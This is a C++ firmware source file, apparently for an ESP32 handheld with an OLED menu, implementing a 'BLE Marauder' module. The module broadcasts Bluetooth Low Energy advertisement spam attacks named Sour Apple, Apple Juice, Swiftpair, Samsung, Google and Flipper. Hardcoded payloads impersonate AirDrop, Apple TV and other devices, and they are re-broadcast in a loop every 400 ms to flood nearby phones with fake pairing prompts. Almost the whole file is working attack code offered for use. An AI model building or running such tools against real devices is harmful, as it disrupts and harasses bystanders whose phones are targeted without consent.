#include "marauder_ble.h"
#include "utils.h"
#include "icons.h"
#include "menu.h"
#include "config.h"
#include "pins.h"
#include <U8g2lib.h>
#include <NimBLEDevice.h>

extern U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2;

// =============================================
// BLE ATTACK STATE
// =============================================
enum BLEAttackType {
  BLE_ATTACK_NONE,
  BLE_ATTACK_SOUR_APPLE,
  BLE_ATTACK_APPLE_JUICE,
  BLE_ATTACK_SWIFTPAIR,
  BLE_ATTACK_SAMSUNG,
  BLE_ATTACK_GOOGLE,
  BLE_ATTACK_FLIPPER,
  BLE_ATTACK_ALL
};

BLEAttackType currentBLEAttack = BLE_ATTACK_NONE;
bool bleAttackRunning = false;
unsigned long bleLastSend = 0;
int bleSelection = 0;
bool bleInitialized = false;

// =============================================
// DRAW BLE MENU
// =============================================
void drawBleMenu() {
  const char* items[] = {
    "🍎 Sour Apple",
    "🧃 Apple Juice",
    "📱 Swiftpair Spam",
    "📱 Samsung Spam",
    "📱 Google Spam",
    "🦈 Flipper Spam",
    "💥 BLE Spam All",
    "⏹️ Stop Attack",
    "< Back"
  };
  int count = 9;

  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawBox(0, 0, 128, 12);
  u8g2.setDrawColor(0);
  u8g2.drawXBMP(2, 1, 10, 10, icon_ble);
  u8g2.drawStr(15, 9, "BLE Attacks");
  u8g2.setDrawColor(1);
  u8g2.drawLine(0, 12, 128, 12);

  if (bleAttackRunning) {
    u8g2.setCursor(100, 9);
    u8g2.print("🔴");
  } else {
    u8g2.setCursor(100, 9);
    u8g2.print("⚪");
  }

  int visibleItems = 5;
  int startIdx = 0;
  if (bleSelection >= visibleItems) {
    startIdx = bleSelection - visibleItems + 1;
  }
  if (startIdx > count - visibleItems) {
    startIdx = count - visibleItems;
  }
  if (startIdx < 0) startIdx = 0;

  for (int i = 0; i < visibleItems && (startIdx + i) < count; i++) {
    int idx = startIdx + i;
    int y = 18 + i * 9;

    if (idx == bleSelection) {
      u8g2.setDrawColor(0);
      u8g2.drawBox(0, y - 1, 128, 10);
      u8g2.setDrawColor(1);
      u8g2.setCursor(3, y + 1);
      u8g2.print(">");
      u8g2.setCursor(12, y + 1);
    } else {
      u8g2.setCursor(3, y + 1);
      u8g2.print(" ");
      u8g2.setCursor(12, y + 1);
    }
    u8g2.print(items[idx]);
  }

  if (startIdx > 0) {
    u8g2.setCursor(120, 16);
    u8g2.print("^");
  }
  if (startIdx + visibleItems < count) {
    u8g2.setCursor(120, 60);
    u8g2.print("v");
  }

  u8g2.sendBuffer();
}

// =============================================
// INIT BLE - Only once
// =============================================
void initBLE() {
  if (!bleInitialized) {
    NimBLEDevice::init("");
    bleInitialized = true;
  }
}

// =============================================
// GENERATE BLE PAYLOAD - FIXED
// =============================================
void sendBLEPayload(const char* deviceName, uint8_t* payload, size_t len) {
  // Skip if too long
  if (len > 31) {
    Serial.println("⚠️ Payload too long, skipping");
    return;
  }
  
  initBLE();
  
  NimBLEServer* pServer = NimBLEDevice::createServer();
  if (pServer == nullptr) {
    Serial.println("❌ Failed to create BLE server");
    return;
  }
  
  NimBLEAdvertising* pAdvertising = pServer->getAdvertising();
  if (pAdvertising == nullptr) {
    Serial.println("❌ Failed to get advertising");
    return;
  }
  
  NimBLEAdvertisementData advData;
  
  // Set complete name
  advData.setName(deviceName);
  
  // Add custom payload if provided
  if (payload != NULL && len > 0 && len <= 31) {
    advData.addData(payload, len);
  }
  
  // Set advertisement type
  advData.setFlags(0x06);
  
  pAdvertising->setAdvertisementData(advData);
  pAdvertising->setScanResponseData(advData);
  
  // Start advertising
  pAdvertising->start();
  delay(80);
  pAdvertising->stop();
  
  // Clean up - remove the problematic deleteServer line
  // NimBLEDevice::deleteServer(pServer); // REMOVED - not available in some versions
}

// =============================================
// SOUR APPLE PAYLOAD
// =============================================
void sendSourApple() {
  const char* name = "AirDrop";
  uint8_t payload[] = {
    0x0A, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0xC0,
    0x27, 0x01, 0x02, 0x03
  };
  sendBLEPayload(name, payload, sizeof(payload));
}

// =============================================
// APPLE JUICE PAYLOAD
// =============================================
void sendAppleJuice() {
  const char* name = "Apple TV";
  uint8_t payload[] = {
    0x14, 0xFF, 0x4C, 0x00, 0x07, 0x0F, 0x00,
    0x20, 0x02, 0xAC, 0x90, 0x85, 0x75, 0x94,
    0x65, 0x01, 0x02, 0x03, 0x04, 0x05, 0x00
  };
  sendBLEPayload(name, payload, sizeof(payload));
}

// =============================================
// SWIFTPAIR PAYLOAD
// =============================================
void sendSwiftpair() {
  const char* name = "ESPN";
  uint8_t payload[32];
  int len = 0;
  payload[len++] = 7 + strlen(name);
  payload[len++] = 0xFF;
  payload[len++] = 0x06;
  payload[len++] = 0x00;
  payload[len++] = 0x03;
  payload[len++] = 0x00;
  payload[len++] = 0x80;
  memcpy(&payload[len], name, strlen(name));
  len += strlen(name);
  sendBLEPayload(name, payload, len);
}

// =============================================
// SAMSUNG PAYLOAD
// =============================================
void sendSamsung() {
  const char* name = "Samsung Galaxy";
  uint8_t payload[] = {
    0x0E, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02,
    0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43,
    0x02
  };
  sendBLEPayload(name, payload, sizeof(payload));
}

// =============================================
// GOOGLE PAYLOAD
// =============================================
void sendGoogle() {
  const char* name = "Google Fast Pair";
  uint8_t payload[] = {
    0x03, 0x03, 0x2C, 0xFE,
    0x06, 0x16, 0x2C, 0xFE, 0x00, 0xB7, 0x27,
    0x02, 0x0A, 0x00
  };
  sendBLEPayload(name, payload, sizeof(payload));
}

// =============================================
// FLIPPER PAYLOAD - FIXED (shorter)
// =============================================
void sendFlipper() {
  const char* name = "Flipper Zero";
  
  // Simpler payload that won't crash
  uint8_t payload[] = {
    0x02, 0x01, 0x06,  // Flags
    0x03, 0x02, 0x80, 0x30,  // 16-bit UUID
    0x05, 0xFF, 0xBA, 0x0F, 0x4C, 0x75  // Manufacturer data
  };
  sendBLEPayload(name, payload, sizeof(payload));
}

// =============================================
// SEND SINGLE ATTACK
// =============================================
void sendSingleAttack(BLEAttackType attack) {
  switch (attack) {
    case BLE_ATTACK_SOUR_APPLE: sendSourApple(); break;
    case BLE_ATTACK_APPLE_JUICE: sendAppleJuice(); break;
    case BLE_ATTACK_SWIFTPAIR: sendSwiftpair(); break;
    case BLE_ATTACK_SAMSUNG: sendSamsung(); break;
    case BLE_ATTACK_GOOGLE: sendGoogle(); break;
    case BLE_ATTACK_FLIPPER: sendFlipper(); break;
    default: break;
  }
}

// =============================================
// SETUP
// =============================================
void marauderBleSetup() {
  currentBLEAttack = BLE_ATTACK_NONE;
  bleAttackRunning = false;
  bleSelection = 0;
  bleInitialized = false;

  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawXBMP(56, 5, 16, 16, icon_ble);
  CenteredStr(25, "BLE Marauder");
  CenteredStr(40, "SELECT: Start Attack");
  CenteredStr(55, "BACK: Exit");
  u8g2.sendBuffer();
}

// =============================================
// LOOP - FIXED
// =============================================
void marauderBleLoop() {
  if (bleAttackRunning) {
    unsigned long now = millis();
    if (now - bleLastSend > 400) {  // Slower = more stable
      bleLastSend = now;
      
      // Send attacks with error handling
      switch (currentBLEAttack) {
        case BLE_ATTACK_SOUR_APPLE: 
          sendSourApple(); 
          break;
        case BLE_ATTACK_APPLE_JUICE: 
          sendAppleJuice(); 
          break;
        case BLE_ATTACK_SWIFTPAIR: 
          sendSwiftpair(); 
          break;
        case BLE_ATTACK_SAMSUNG: 
          sendSamsung(); 
          break;
        case BLE_ATTACK_GOOGLE: 
          sendGoogle(); 
          break;
        case BLE_ATTACK_FLIPPER: 
          sendFlipper(); 
          break;
        case BLE_ATTACK_ALL: {
          // Send one attack at a time, rotate through them
          static int allIndex = 0;
          BLEAttackType attacks[] = {
            BLE_ATTACK_SOUR_APPLE,
            BLE_ATTACK_APPLE_JUICE,
            BLE_ATTACK_SWIFTPAIR,
            BLE_ATTACK_SAMSUNG,
            BLE_ATTACK_GOOGLE,
            BLE_ATTACK_FLIPPER
          };
          sendSingleAttack(attacks[allIndex % 6]);
          allIndex++;
          break;
        }
        default: break;
      }
    }

    if (isButtonPressed(BTN_BACK)) {
      bleAttackRunning = false;
      currentBLEAttack = BLE_ATTACK_NONE;
      // Clean up BLE
      if (bleInitialized) {
        NimBLEDevice::deinit();
        bleInitialized = false;
      }
      drawBleMenu();
    }
    return;
  }

  drawBleMenu();

  if (isButtonPressed(BTN_UP)) {
    bleSelection--;
    if (bleSelection < 0) bleSelection = 8;
    drawBleMenu();
  }
  
  if (isButtonPressed(BTN_DOWN)) {
    bleSelection++;
    if (bleSelection > 8) bleSelection = 0;
    drawBleMenu();
  }
  
  if (isButtonPressed(BTN_SELECT)) {
    switch (bleSelection) {
      case 0: currentBLEAttack = BLE_ATTACK_SOUR_APPLE; break;
      case 1: currentBLEAttack = BLE_ATTACK_APPLE_JUICE; break;
      case 2: currentBLEAttack = BLE_ATTACK_SWIFTPAIR; break;
      case 3: currentBLEAttack = BLE_ATTACK_SAMSUNG; break;
      case 4: currentBLEAttack = BLE_ATTACK_GOOGLE; break;
      case 5: currentBLEAttack = BLE_ATTACK_FLIPPER; break;
      case 6: currentBLEAttack = BLE_ATTACK_ALL; break;
      case 7: 
        bleAttackRunning = false; 
        currentBLEAttack = BLE_ATTACK_NONE; 
        if (bleInitialized) {
          NimBLEDevice::deinit();
          bleInitialized = false;
        }
        drawBleMenu(); 
        return;
      case 8: 
        if (bleInitialized) {
          NimBLEDevice::deinit();
          bleInitialized = false;
        }
        exitModule(); 
        return;
    }
    bleAttackRunning = true;
    bleLastSend = millis();
    // Initialize BLE when starting
    initBLE();
  }
  
  if (isButtonPressed(BTN_BACK)) {
    if (bleAttackRunning) { 
      bleAttackRunning = false; 
      currentBLEAttack = BLE_ATTACK_NONE; 
      if (bleInitialized) {
        NimBLEDevice::deinit();
        bleInitialized = false;
      }
    }
    exitModule();
    return;
  }

  delay(20);
}